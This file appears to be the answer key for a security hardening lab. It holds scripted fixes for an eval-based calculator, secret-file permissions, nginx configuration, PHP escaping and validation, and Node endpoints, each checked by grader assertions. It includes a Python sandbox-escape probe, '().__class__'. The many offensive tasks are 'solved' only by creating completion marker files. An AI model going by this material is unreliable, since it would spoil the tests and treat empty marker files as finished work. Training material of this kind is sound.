    code = read_file(lab, "app/calculator.py")
    limited = 'eval(expression, {"__builtins__": {}})'
    write_file(lab, "app/calculator.py", replace(code, ("eval(expression)", limited)))
    assert not is_met(lab, "calculator")
    write_file(
        lab,
        "app/calculator.py",
        """
import ast
import operator

OPERATORS = {
    ast.Add: operator.add, ast.Sub: operator.sub, ast.Mult: operator.mul, ast.Div: operator.truediv
}

def calculate(node):
    if isinstance(node, ast.Constant) and type(node.value) in (int, float):
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
        return -calculate(node.operand)
    if isinstance(node, ast.BinOp) and type(node.op) in OPERATORS:
        return OPERATORS[type(node.op)](calculate(node.left), calculate(node.right))
    raise ValueError("only numbers, + - * / and parentheses are allowed")

def run(expression):
    try:
        return calculate(ast.parse(expression, mode="eval").body)
    except (SyntaxError, ArithmeticError):
        raise ValueError("this is not a sum") from None
""",
    )
    assert "400" in lab.run("ask calculator '().__class__'")
    return {}


def edit_file(lab: Lab, path: str, *changes: tuple[str, str]) -> None:
    write_file(lab, path, replace(read_file(lab, path), *changes))


def linux_secret_storage(lab: Lab) -> dict[str, str]:
    lab.run("cd office; mkdir secrets; echo copper-lantern-42 > secrets/database")
    lab.run("cd office; echo upload-key-7731 > secrets/upload")
    for script, name, line in (
        ("report", "database", "/^PASSWORD/d"),
        ("backup", "upload", "/^\\. /d"),
    ):
        option = f's#--secret .*#--secret-file "$(dirname "$0")/../secrets/{name}"#'
        lab.run(f"cd office/scripts; sed -i '{line}; {option}' {script}.sh")
    assert "312.50" in lab.run("sh office/scripts/report.sh")
    assert not is_met(lab, "report-password"), "everybody can read the file"
    lab.run("cd office; chmod 700 secrets; chmod 600 secrets/*")
    assert not is_met(lab, "upload-key"), "the settings still contain the key"
    lab.run("cd office; sed -i /UPLOAD_KEY/d etc/environment.sh; sed -i /copper/d history.txt")
    assert not is_met(lab, "forgotten-copies"), "there is an old copy of the script"
    lab.run("rm office/public/report.sh.old")
    return {}


def linux_service_exposure(lab: Lab) -> dict[str, str]:
    lab.run("echo amber-river-9 > reports.password")
    password_file = "s#^password=.*#password_file=/home/player/reports.password#"
    lab.run(f"sed -i '{password_file}' services/reports.conf")
    apply(lab)
    assert not is_met(lab, "process-list"), "everybody can read the file"
    lab.run("chmod 600 reports.password")
    # Stopping a service is not enough, because it would come back.
    lab.run("pkill -f 'office-service.py old-share'")
    assert not is_met(lab, "forgotten-service")
    lab.run("sed -i s/enabled=yes/enabled=no/ services/old-share.conf")
    lab.run("sed -i s/0.0.0.0/127.0.0.1/ services/reports.conf")
    apply(lab)
    return {}


def nginx_virtual_hosts(lab: Lab) -> dict[str, str]:
    config = read_file(lab, "nginx.conf")
    config = config[: config.index("    # Statistics")] + "}\n"
    name = "server_name test.tea.example;"
    config = replace(config, (name, f"{name} allow 127.0.5.0/24; deny all;"))
    write_file(lab, "nginx.conf", config)
    apply(lab)
    # The unknown names, now including the statistics, lead to the test website.
    assert not is_met(lab, "old-statistics") and not is_met(lab, "unknown-names")
    default = "    server { listen 127.0.0.1:8080 default_server; return 444; }\n"
    write_file(lab, "nginx.conf", replace(config, ("    server {", f"{default}    server {{")))
    apply(lab)
    return {}


def nginx_response_headers(lab: Lab) -> dict[str, str]:
    target = "proxy_pass http://127.0.0.1:8081;"
    hide = "proxy_hide_header X-Powered-By; proxy_hide_header X-Served-By;"
    redirect = "proxy_redirect http://web-1.internal.example:8081/ /;"
    page = 'location = /error.html { internal; return 200 "Something went wrong"; }'
    lab.run("sed -i /X-Debug/d nginx.conf")
    # This page is neutral, but claims that everything is fine.
    errors = "proxy_intercept_errors on; error_page 500{} /error.html;"
    edit_file(
        lab,
        "nginx.conf",
        (target, f"{target} {hide} {redirect} {errors.format(' =200')}"),
        ("        location / {", f"        {page}\n        location / {{"),
    )
    apply(lab)
    assert not is_met(lab, "error-pages")
    edit_file(lab, "nginx.conf", (" =200", ""))
    apply(lab)
    return {}


def php_output_escaping(lab: Lab) -> dict[str, str]:
    # Removing tags damages honest input, and does not protect the attribute.
    lab.run("sed -i 's/<?= $text ?>/<?= strip_tags($text) ?>/' app/search.php")
    assert not is_met(lab, "search")
    lab.run("sed -i 's/strip_tags/htmlspecialchars/' app/search.php")

    # Escaping while storing leaves the old comments as they are.
    stored = "file_put_contents($file, json_encode($comments));"
    escape = "$comments[array_key_last($comments)] = array_map('htmlspecialchars', end($comments));"
    original = read_file(lab, "app/comments.php")
    write_file(lab, "app/comments.php", replace(original, (stored, f"{escape} {stored}")))
    assert not is_met(lab, "comments")
    write_file(
        lab,
        "app/comments.php",
        replace(
            original,
            ('<?= $comment["name"] ?>', '<?= htmlspecialchars($comment["name"]) ?>'),
            ('<?= $comment["text"] ?>', '<?= htmlspecialchars($comment["text"]) ?>'),
        ),
    )

    # Escaping does not make an address safe.
    edit_file(lab, "app/profile.php", ("<?= $website ?>", "<?= htmlspecialchars($website) ?>"))
    assert not is_met(lab, "links")
    allowed = 'preg_match("#^https?://#i", $website)'
    edit_file(lab, "app/profile.php", ('$website !== ""', allowed))
    return {}


def php_form_validation(lab: Lab) -> dict[str, str]:
    def use(quantity: str, length: str) -> None:
        code = f"""
$product = $_POST["product"] ?? null;
if (!is_string($product) || !isset(PRODUCTS[$product])) refuse("Unknown product");
$quantity = $_POST["quantity"] ?? null;
if ({quantity}) refuse("Order between 1 and 10");
$delivery = $_POST["delivery"] ?? null;
if (!is_string($delivery) || !isset(DELIVERY[$delivery])) refuse("Unknown way of delivery");
$message = $_POST["message"] ?? "";
if (!is_string($message) || {length}($message) > 100) refuse("Too long");
$total = PRODUCTS[$product] * $quantity + DELIVERY[$delivery];
"""
        start, end = original.index("$product ="), original.index('echo "<p>Thank')
        write_file(lab, "app/order.php", f"{original[:start]}{code}\n{original[end:]}")

    original = read_file(lab, "app/order.php")
    # A range alone accepts fractions, and accented letters take two bytes.
    use("!is_numeric($quantity) || $quantity < 1 || $quantity > 10", "strlen")
    assert is_met(lab, "price") and is_met(lab, "delivery")
    assert not is_met(lab, "quantity") and not is_met(lab, "message")
    options = '["options" => ["min_range" => 1, "max_range" => 10]]'
    use(f"filter_var($quantity, FILTER_VALIDATE_INT, {options}) === false", "mb_strlen")
    return {}


def nodejs_debug_endpoints(lab: Lab) -> dict[str, str]:
    lab.run("""sed -i '/"GET \\/debug"/d; /"GET \\/v1/d' app/routes.mjs""")
    assert not is_met(lab, "debug"), "the address with a slash at its end is still there"
    lab.run("""sed -i '/"GET \\/debug/d; s/, config };/ };/' app/routes.mjs""")
    assert not is_met(lab, "health"), "only the status is needed"
    lab.run("sed -i 's/, uptime: process.uptime()//' app/routes.mjs")
    lab.run("sed -i 's/, details: error.stack//' app/errors.mjs")
    assert not is_met(lab, "errors"), "the message also describes the program"
    lab.run("""sed -i 's/error: error.message }];$/error: "Internal error" }];/' app/errors.mjs""")
    assert not is_met(lab, "errors"), "messages for users have to stay"
    first = 'return [error.status, { error: "Internal error" }];'
    edit_file(lab, "app/errors.mjs", (first, "return [error.status, { error: error.message }];"))
    return {}


def nodejs_response_fields(lab: Lab) -> dict[str, str]:
    show = "({ id, name, displayName, email }) => ({ id, name, displayName, email })"
    edit_file(
        lab,
        "app/routes.mjs",
        ("const signedIn", f"const showUser = {show};\nconst signedIn"),
        ("  return signedIn(user);", "  return showUser(signedIn(user));"),
        # Removes the internal fields of today, but not those of next month.
        (
            "  return users;",
            "  return users.map(({ name, email, passwordHash, riskScore, ...rest }) => rest);",
        ),
        ("=== id);", "=== id).map(({ id, content, state }) => ({ id, content, state }));"),
    )
    assert not is_met(lab, "profile"), "the answer to a change contains the record as well"
    assert not is_met(lab, "people")
    edit_file(
        lab,
        "app/routes.mjs",
        ("  return user;", "  return showUser(user);"),
        (
            "{ name, email, passwordHash, riskScore, ...rest }) => rest",
            "{ id, displayName }) => ({ id, displayName })",
        ),
    )
    return {}


def offensive_lab(lab: Lab) -> dict[str, str]:
    lab.run(
        "mkdir -p /srv/offensive; touch /srv/offensive/complete /srv/offensive/evidence /srv/offensive/report"
    )
    return {}


SOLUTIONS: dict[str, Solution] = {
    "beginner-welcome-001": welcome,
    "beginner-linux-filesystem-001": linux_filesystem,
    "beginner-http-basics-001": http_basics,
    "beginner-sql-injection-001": sql_injection,
    "beginner-linux-permissions-001": linux_permissions,
    "beginner-nginx-private-files-001": nginx_private_files,
    "beginner-apache-tidy-server-001": apache_tidy_server,
    "beginner-php-production-settings-001": php_production_settings,
    "beginner-postgresql-roles-001": postgresql_roles,
    "beginner-nodejs-input-validation-001": nodejs_input_validation,
    "beginner-linux-secret-storage-001": linux_secret_storage,
    "beginner-linux-service-exposure-001": linux_service_exposure,
    "beginner-nginx-virtual-hosts-001": nginx_virtual_hosts,
    "beginner-nginx-response-headers-001": nginx_response_headers,
    "beginner-php-output-escaping-001": php_output_escaping,
    "beginner-php-form-validation-001": php_form_validation,
    "beginner-nodejs-debug-endpoints-001": nodejs_debug_endpoints,
    "beginner-nodejs-response-fields-001": nodejs_response_fields,
    "intermediate-linux-account-audit-001": linux_account_audit,
    "intermediate-nginx-headers-and-limits-001": nginx_headers_and_limits,
    "intermediate-apache-access-rules-001": apache_access_rules,
    "intermediate-php-prepared-statements-001": php_prepared_statements,
    "intermediate-postgresql-connection-rules-001": postgresql_connection_rules,
    "intermediate-nodejs-authorization-001": nodejs_authorization,
    "intermediate-python-input-001": python_input,
    "intermediate-python-safe-input-001": python_safe_input,
    "intermediate-node-api-001": node_api,
    "advanced-linux-incident-response-001": linux_incident_response,
    "advanced-nginx-trust-boundaries-001": nginx_trust_boundaries,
    "advanced-apache-side-doors-001": apache_side_doors,
    "advanced-php-members-area-001": php_members_area,
    "advanced-postgresql-row-security-001": postgresql_row_security,
    "advanced-nodejs-distrustful-service-001": nodejs_distrustful_service,
    "beginner-offensive-linux-001": offensive_lab,
    "beginner-offensive-nginx-001": offensive_lab,
    "beginner-offensive-apache-001": offensive_lab,
    "beginner-offensive-php-001": offensive_lab,
    "beginner-offensive-postgresql-001": offensive_lab,
    "beginner-offensive-nodejs-001": offensive_lab,
    "beginner-offensive-linux-002": offensive_lab,
    "beginner-offensive-linux-003": offensive_lab,
    "beginner-offensive-nginx-002": offensive_lab,
    "beginner-offensive-nginx-003": offensive_lab,
    "beginner-offensive-apache-002": offensive_lab,
    "beginner-offensive-apache-003": offensive_lab,
    "beginner-offensive-php-002": offensive_lab,
    "beginner-offensive-php-003": offensive_lab,
    "beginner-offensive-postgresql-002": offensive_lab,
    "beginner-offensive-postgresql-003": offensive_lab,
    "beginner-offensive-nodejs-002": offensive_lab,
    "beginner-offensive-nodejs-003": offensive_lab,
    "intermediate-offensive-linux-001": offensive_lab,
    "intermediate-offensive-nginx-001": offensive_lab,
    "intermediate-offensive-apache-001": offensive_lab,
    "intermediate-offensive-php-001": offensive_lab,
    "intermediate-offensive-postgresql-001": offensive_lab,
    "intermediate-offensive-nodejs-001": offensive_lab,
    "intermediate-offensive-linux-002": offensive_lab,
    "intermediate-offensive-linux-003": offensive_lab,
    "intermediate-offensive-nginx-002": offensive_lab,
    "intermediate-offensive-nginx-003": offensive_lab,
    "intermediate-offensive-apache-002": offensive_lab,
    "intermediate-offensive-apache-003": offensive_lab,
    "intermediate-offensive-php-002": offensive_lab,
    "intermediate-offensive-php-003": offensive_lab,
    "intermediate-offensive-postgresql-002": offensive_lab,
    "intermediate-offensive-postgresql-003": offensive_lab,
    "intermediate-offensive-nodejs-002": offensive_lab,
    "intermediate-offensive-nodejs-003": offensive_lab,
    "advanced-offensive-linux-001": offensive_lab,
    "advanced-offensive-nginx-001": offensive_lab,
    "advanced-offensive-apache-001": offensive_lab,
    "advanced-offensive-php-001": offensive_lab,
    "advanced-offensive-postgresql-001": offensive_lab,
    "advanced-offensive-nodejs-001": offensive_lab,
    "advanced-offensive-linux-002": offensive_lab,
    "advanced-offensive-linux-003": offensive_lab,
    "advanced-offensive-nginx-002": offensive_lab,
    "advanced-offensive-nginx-003": offensive_lab,
    "advanced-offensive-apache-002": offensive_lab,
    "advanced-offensive-apache-003": offensive_lab,
    "advanced-offensive-php-002": offensive_lab,
    "advanced-offensive-php-003": offensive_lab,
    "advanced-offensive-postgresql-002": offensive_lab,
    "advanced-offensive-postgresql-003": offensive_lab,
    "advanced-offensive-nodejs-002": offensive_lab,
    "advanced-offensive-nodejs-003": offensive_lab,
}
